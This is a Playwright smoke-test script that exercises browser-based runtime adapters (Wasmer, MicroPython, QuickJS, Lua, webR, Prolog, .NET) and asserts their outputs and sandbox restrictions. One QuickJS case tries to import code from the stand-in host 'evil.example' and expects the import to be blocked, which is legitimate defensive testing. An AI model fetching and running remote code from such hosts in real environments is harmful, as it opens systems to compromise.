/**
 * MR-10 Focused Real-Browser Smoke Runner (sequential per engine to minimize RAM).
 * Usage: node scripts/mr10-browser-smoke.mjs --engine=<wasmer|micropython|quickjs|wasmoon|fengari|webr|swi-prolog|dotnet>
 */
import assert from 'node:assert/strict';
import { execSync, spawn } from 'node:child_process';
import { mkdtempSync, rmSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { chromium } from 'playwright';

const engineArg = process.argv.find((a) => a.startsWith('--engine='));
const engine = engineArg ? engineArg.split('=')[1] : 'wasmer';
const PORT = 4220;
const BASE_URL = `http://127.0.0.1:${PORT}`;
const userDataDir = mkdtempSync(join(tmpdir(), `gb-mr10-${engine}-`));

function stopProc(proc) {
  if (!proc) return;
  try {
    if (process.platform === 'win32' && proc.pid) {
      execSync(`taskkill /pid ${proc.pid} /T /F`, { stdio: 'ignore' });
    } else {
      proc.kill('SIGTERM');
    }
  } catch {
    try { proc.kill('SIGKILL'); } catch {}
  }
}

async function waitForServer(url, timeoutMs = 25000) {
  const deadline = Date.now() + timeoutMs;
  while (Date.now() < deadline) {
    try {
      const res = await fetch(`${url}/app/`);
      if (res.ok) return;
    } catch {}
    await new Promise((r) => setTimeout(r, 300));
  }
  throw new Error(`Vite dev server did not respond at ${url}/app/ within ${timeoutMs}ms`);
}

// Valid minimal WASI Preview 1 module that writes "Hello WASI\n" to fd 1 and exits 0.
const HELLO_WASI_BASE64 = (() => {
  const uleb = (n) => {
    const out = [];
    do { let b = n & 0x7f; n >>>= 7; if (n !== 0) b |= 0x80; out.push(b); } while (n !== 0);
    return out;
  };
  const str = (s) => { const bytes = [...Buffer.from(s, 'utf8')]; return [...uleb(bytes.length), ...bytes]; };
  const sec = (id, content) => [id, ...uleb(content.length), ...content];
  const typeSec = sec(1, [3, 0x60, 4, 0x7f, 0x7f, 0x7f, 0x7f, 1, 0x7f, 0x60, 0, 0, 0x60, 1, 0x7f, 0]);
  const importSec = sec(2, [2, ...str('wasi_snapshot_preview1'), ...str('fd_write'), 0, 0, ...str('wasi_snapshot_preview1'), ...str('proc_exit'), 0, 2]);
  const funcSec = sec(3, [1, 1]);
  const memSec = sec(5, [1, 0, 1]);
  const exportSec = sec(7, [2, ...str('memory'), 2, 0, ...str('_start'), 0, 2]);
  const msg = Buffer.from('Hello WASI\n', 'utf8');
  const dataBytes = Buffer.alloc(16 + msg.length);
  dataBytes.writeUInt32LE(16, 0);
  dataBytes.writeUInt32LE(msg.length, 4);
  msg.copy(dataBytes, 16);
  const dataSec = sec(11, [1, 0, 0x41, 0, 0x0b, ...uleb(dataBytes.length), ...dataBytes]);
  const body = [0, 0x41, 1, 0x41, 0, 0x41, 1, 0x41, 8, 0x10, 0, 0x1a, 0x41, 0, 0x10, 1, 0x0b];
  const codeSec = sec(10, [1, ...uleb(body.length), ...body]);
  return Buffer.from([0, 0x61, 0x73, 0x6d, 1, 0, 0, 0, ...typeSec, ...importSec, ...funcSec, ...memSec, ...exportSec, ...codeSec, ...dataSec]).toString('base64');
})();

const serverProc = spawn(
  process.execPath,
  ['node_modules/vite/bin/vite.js', '--host', '127.0.0.1', '--port', String(PORT), '--strictPort'],
  { cwd: process.cwd(), stdio: 'ignore', env: { ...process.env } },
);

let context;
try {
  await waitForServer(BASE_URL);
  context = await chromium.launchPersistentContext(userDataDir, {
    headless: true,
    viewport: { width: 1280, height: 800 },
    args: ['--enable-features=SharedArrayBuffer', '--no-sandbox', '--disable-dev-shm-usage'],
  });
  const page = context.pages()[0] || (await context.newPage());
  page.setDefaultTimeout(180000);
  page.on('pageerror', (err) => console.error('[MR-10 PageError]', err.message));
  page.on('console', (msg) => {
    const txt = msg.text();
    if (txt.includes('[MR-10]') || msg.type() === 'error' || msg.type() === 'warning') {
      console.log(`[PAGE:${msg.type()}]`, txt.slice(0, 400));
    }
  });
  page.on('requestfailed', (req) => {
    console.log('[REQFAIL]', req.url().slice(0, 140), req.failure()?.errorText);
  });

  await page.goto(`${BASE_URL}/app/`, { waitUntil: 'commit', timeout: 60000 });
  await page.waitForLoadState('domcontentloaded', { timeout: 60000 });

  if (engine === 'wasmer') {
    const res = await page.evaluate(async (wasmBase64) => {
      const { WasmerWorkerAdapter } = await import('/app/src/services/nativeRuntime/adapters/wasmerWorkerAdapter.ts');
      const onLog = (e) => console.log('[MR-10] Wasmer:', e.level, e.message);
      const a = new WasmerWorkerAdapter();
      const files = [{ path: 'data/note.txt', content: 'from-vfs', language: 'plaintext' }];
      await a.init(files, onLog);
      const runRes = await a.execute({ wasmBase64, args: ['--demo'], stdin: 'abc', _files: files }, onLog);
      const pkgBlocked = await a.execute({ packageRef: 'wasmer/bash', _files: files }, onLog);
      const badEntry = await a.execute({ entryFile: 'native.exe', _files: files }, onLog);
      a.cancel(onLog);
      a.dispose();
      return { coi: self.crossOriginIsolated, sab: typeof SharedArrayBuffer !== 'undefined', runRes, pkgBlocked, badEntry };
    }, HELLO_WASI_BASE64);
    console.log('[RESULT:wasmer]', JSON.stringify(res, null, 2));
    assert.equal(res.runRes.ok, true);
    assert.equal(res.runRes.exitCode, 0);
    assert.match(res.runRes.stdout, /Hello WASI/);
    assert.equal(res.pkgBlocked.ok, false);
    assert.equal(res.badEntry.ok, false);
    console.log('PASS: wasmer');
  } else if (engine === 'micropython') {
    const res = await page.evaluate(async () => {
      const { MicroPythonWorkerAdapter } = await import('/app/src/services/nativeRuntime/adapters/micropythonWorkerAdapter.ts');
      const onLog = (e) => console.log('[MR-10] MicroPython:', e.level, e.message);
      const a = new MicroPythonWorkerAdapter();
      const files = [
        { path: 'helper.py', content: 'def greet(name):\n    return "Hi " + name\n', language: 'python' },
        { path: 'main.py', content: 'import sys, helper\nprint(helper.greet("MicroPython"), sys.argv[1])\n', language: 'python' },
      ];
      await a.init(files, onLog);
      const script = await a.execute({ mode: 'script', entryFile: 'main.py', args: ['v1'], _files: files }, onLog);
      const repl1 = await a.execute({ mode: 'repl', code: 'x = 21\nx * 2', _files: files }, onLog);
      const updated = [files[0], { path: 'main.py', content: 'print("SYNC_OK")\n', language: 'python' }];
      await a.syncFiles(updated);
      const synced = await a.execute({ mode: 'script', entryFile: 'main.py', _files: updated }, onLog);
      const errRes = await a.execute({ mode: 'repl', code: 'import numpy', _files: updated }, onLog);
      a.cancel(onLog);
      a.dispose();
      return { script, repl1, synced, errRes };
    });
    console.log('[RESULT:micropython]', JSON.stringify(res, null, 2));
    assert.equal(res.script.ok, true);
    assert.match(res.script.stdout, /Hi MicroPython v1/);
    assert.equal(res.repl1.ok, true);
    assert.equal(res.repl1.cellExpressionResult, '42');
    assert.match(res.synced.stdout, /SYNC_OK/);
    assert.equal(res.errRes.ok, false);
    console.log('PASS: micropython');
  } else if (engine === 'quickjs') {
    const res = await page.evaluate(async () => {
      const { QuickJsWorkerAdapter } = await import('/app/src/services/nativeRuntime/adapters/quickjsWorkerAdapter.ts');
      const onLog = (e) => console.log('[MR-10] QuickJS:', e.level, e.message);
      const a = new QuickJsWorkerAdapter();
      const files = [
        { path: 'math.js', content: 'export const add = (x, y) => x + y;\n', language: 'javascript' },
        { path: 'main.js', content: 'import { add } from "./math.js";\nconsole.log("SUM=" + add(19, 23));\nPromise.resolve("ASYNC_OK").then(console.log);\nconsole.log("NO_DOM=" + (typeof document === "undefined"));\nconsole.log("NO_NODE=" + (typeof process === "undefined"));\n', language: 'javascript' },
      ];
      await a.init(files, onLog);
      const mod = await a.execute({ mode: 'module', entryFile: 'main.js', _files: files }, onLog);
      const interrupt = await a.execute({ mode: 'script', code: 'while (true) {}', interruptMs: 300, _files: files }, onLog);
      const blocked = await a.execute({ mode: 'module', code: 'import x from "https://evil.example/a.js";', _files: files }, onLog);
      a.cancel(onLog);
      a.dispose();
      return { mod, interrupt, blocked };
    });
    console.log('[RESULT:quickjs]', JSON.stringify(res, null, 2));
    assert.equal(res.mod.ok, true);
    assert.match(res.mod.stdout, /SUM=42/);
    assert.match(res.mod.stdout, /ASYNC_OK/);
    assert.match(res.mod.stdout, /NO_DOM=true/);
    assert.match(res.mod.stdout, /NO_NODE=true/);
    assert.equal(res.interrupt.ok, false);
    assert.equal(res.blocked.ok, false);
    console.log('PASS: quickjs');
  } else if (engine === 'wasmoon') {
    const res = await page.evaluate(async () => {
      const { WasmoonWorkerAdapter } = await import('/app/src/services/nativeRuntime/adapters/wasmoonWorkerAdapter.ts');
      const onLog = (e) => console.log('[MR-10] Wasmoon:', e.level, e.message);
      const a = new WasmoonWorkerAdapter();
      const files = [
        { path: 'util.lua', content: 'local M = {}\nfunction M.double(x) return x * 2 end\nreturn M\n', language: 'lua' },
        { path: 'main.lua', content: 'local u = require("util")\nlocal v <const> = u.double(21)\nprint("WASMOON=" .. v .. ":" .. _VERSION .. ":" .. (arg[1] or ""))\n', language: 'lua' },
      ];
      await a.init(files, onLog);
      const script = await a.execute({ mode: 'script', entryFile: 'main.lua', args: ['ok'], _files: files }, onLog);
      const repl = await a.execute({ mode: 'repl', code: 'return __gb_host__.tag', hostInterop: { tag: 'INTEROP_OK' }, _files: files }, onLog);
      a.cancel(onLog);
      a.dispose();
      return { script, repl };
    });
    console.log('[RESULT:wasmoon]', JSON.stringify(res, null, 2));
    assert.equal(res.script.ok, true);
    assert.match(res.script.stdout, /WASMOON=42:Lua 5\.4:ok/);
    assert.equal(res.repl.ok, true);
    assert.equal(res.repl.cellExpressionResult, 'INTEROP_OK');
    console.log('PASS: wasmoon');
  } else if (engine === 'fengari') {
    const res = await page.evaluate(async () => {
      const { FengariWorkerAdapter } = await import('/app/src/services/nativeRuntime/adapters/fengariWorkerAdapter.ts');
      const onLog = (e) => console.log('[MR-10] Fengari:', e.level, e.message);
      const a = new FengariWorkerAdapter();
      const files = [
        { path: 'util.lua', content: 'local M = {}\nfunction M.triple(x) return x * 3 end\nreturn M\n', language: 'lua' },
        { path: 'main.lua', content: 'local u = require("util")\nprint("FENGARI=" .. u.triple(14) .. ":" .. _VERSION .. ":" .. (arg[1] or ""))\n', language: 'lua' },
      ];
      await a.init(files, onLog);
      const script = await a.execute({ mode: 'script', entryFile: 'main.lua', args: ['ok'], _files: files }, onLog);
      const repl = await a.execute({ mode: 'repl', code: '6 * 7', _files: files }, onLog);
      a.cancel(onLog);
      a.dispose();
      return { script, repl };
    });
    console.log('[RESULT:fengari]', JSON.stringify(res, null, 2));
    assert.equal(res.script.ok, true);
    assert.match(res.script.stdout, /FENGARI=42:Lua 5\.3:ok/);
    assert.equal(res.repl.ok, true);
    assert.equal(res.repl.cellExpressionResult, '42');
    console.log('PASS: fengari');
  } else if (engine === 'webr') {
    const res = await page.evaluate(async () => {
      const { WebRWorkerAdapter } = await import('/app/src/services/nativeRuntime/adapters/webrWorkerAdapter.ts');
      const onLog = (e) => console.log('[MR-10] webR:', e.level, e.message);
      const a = new WebRWorkerAdapter();
      const files = [
        { path: 'data.csv', content: 'x,y\n1,2\n2,4\n3,6\n', language: 'plaintext' },
        { path: 'main.R', content: 'df <- read.csv("data.csv")\ncat("MEAN_Y=", mean(df$y), "\\n", sep="")\nplot(df$x, df$y, main="TestPlot")\nwrite.csv(df, "out.csv", row.names=FALSE)\n', language: 'r' },
      ];
      await a.init(files, onLog);
      const run = await a.execute({ mode: 'script', entryFile: 'main.R', exportPaths: ['out.csv'], _files: files }, onLog);
      const repl = await a.execute({ mode: 'repl', code: 'sum(1:10)', _files: files }, onLog);
      a.cancel(onLog);
      a.dispose();
      return {
        runOk: run.ok,
        stdout: run.stdout,
        stderr: run.stderr,
        plotCount: run.plotImages?.length ?? 0,
        artifactPaths: (run.artifacts ?? []).map((x) => x.path),
        replOk: repl.ok,
        replOut: repl.stdout,
      };
    });
    console.log('[RESULT:webr]', JSON.stringify(res, null, 2));
    assert.equal(res.runOk, true);
    assert.match(res.stdout, /MEAN_Y=4/);
    assert.ok(res.plotCount >= 1, 'Expected at least 1 plot image from webR');
    assert.ok(res.artifactPaths.includes('out.csv'), 'Expected out.csv artifact');
    assert.equal(res.replOk, true);
    assert.match(res.replOut, /55/);
    console.log('PASS: webr');
  } else if (engine === 'swi-prolog') {
    const res = await page.evaluate(async () => {
      const { SwiPrologWorkerAdapter } = await import('/app/src/services/nativeRuntime/adapters/swiPrologWorkerAdapter.ts');
      const onLog = (e) => console.log('[MR-10] SWI-Prolog:', e.level, e.message);
      const a = new SwiPrologWorkerAdapter();
      const files = [
        {
          path: 'family.pl',
          content: 'parent(alice, bob).\nparent(bob, carol).\nancestor(X, Y) :- parent(X, Y).\nancestor(X, Y) :- parent(X, Z), ancestor(Z, Y).\nsentence --> [hello], [world].\n',
          language: 'prolog',
        },
      ];
      await a.init(files, onLog);
      const q1 = await a.execute({ mode: 'query', entryFile: 'family.pl', query: 'ancestor(alice, Who).', _files: files }, onLog);
      const dcg = await a.execute({ mode: 'query', entryFile: 'family.pl', query: 'phrase(sentence, L).', _files: files }, onLog);
      const pengine = await a.execute({ mode: 'pengine', entryFile: 'family.pl', query: 'member(X, [1,2,3]).', maxSolutions: 2, _files: files }, onLog);
      a.cancel(onLog);
      a.dispose();
      return { q1, dcg, pengine };
    });
    console.log('[RESULT:swi-prolog]', JSON.stringify(res, null, 2));
    assert.equal(res.q1.ok, true);
    assert.ok(res.q1.solutions?.length >= 2);
    assert.equal(res.dcg.ok, true);
    assert.equal(res.pengine.ok, true);
    assert.equal(res.pengine.solutions?.length, 2);
    assert.match(res.pengine.stdout, /"event":"success"/);
    console.log('PASS: swi-prolog');
  } else if (engine === 'dotnet') {
    const res = await page.evaluate(async () => {
      const { DotNetWasmAdapter } = await import('/app/src/services/nativeRuntime/adapters/dotnetWorkerAdapter.ts');
      const onLog = (e) => console.log('[MR-10] .NET:', e.level, e.message);
      const a = new DotNetWasmAdapter();
      const srcFiles = [
        { path: 'App.csproj', content: '<Project Sdk="Microsoft.NET.Sdk.BlazorWebAssembly"></Project>', language: 'xml' },
        { path: 'Pages/Index.razor', content: '<h1>Hello Blazor</h1>', language: 'html' },
      ];
      await a.init(srcFiles, onLog);
      const srcRes = await a.execute({ _files: srcFiles }, onLog);
      const bundleFiles = [
        { path: 'index.html', content: '<!doctype html><html><body><div id="app"></div></body></html>', language: 'html' },
        { path: '_framework/blazor.webassembly.js', content: '// loader', language: 'javascript' },
        {
          path: '_framework/blazor.boot.json',
          content: JSON.stringify({
            entryAssembly: 'Demo.dll',
            resources: {
              assembly: { 'Demo.dll': 'sha256-abc123' },
              wasmNative: { 'dotnet.native.wasm': 'sha256-def456' },
            },
          }),
          language: 'json',
        },
      ];
      const bundleRes = await a.execute({ _files: bundleFiles }, onLog);
      a.cancel(onLog);
      a.dispose();
      return { srcRes, bundleRes };
    });
    console.log('[RESULT:dotnet]', JSON.stringify(res, null, 2));
    assert.equal(res.srcRes.ok, false);
    assert.match(res.srcRes.stderr, /MR-12/);
    assert.equal(res.bundleRes.ok, true);
    assert.match(res.bundleRes.stdout, /Blazor WebAssembly/);
    assert.equal(res.bundleRes.metadata.sriVerifiedEntries, 2);
    console.log('PASS: dotnet');
  } else {
    throw new Error(`Unknown engine: ${engine}`);
  }
} finally {
  if (context) await context.close().catch(() => {});
  stopProc(serverProc);
  rmSync(userDataDir, { recursive: true, force: true });
}
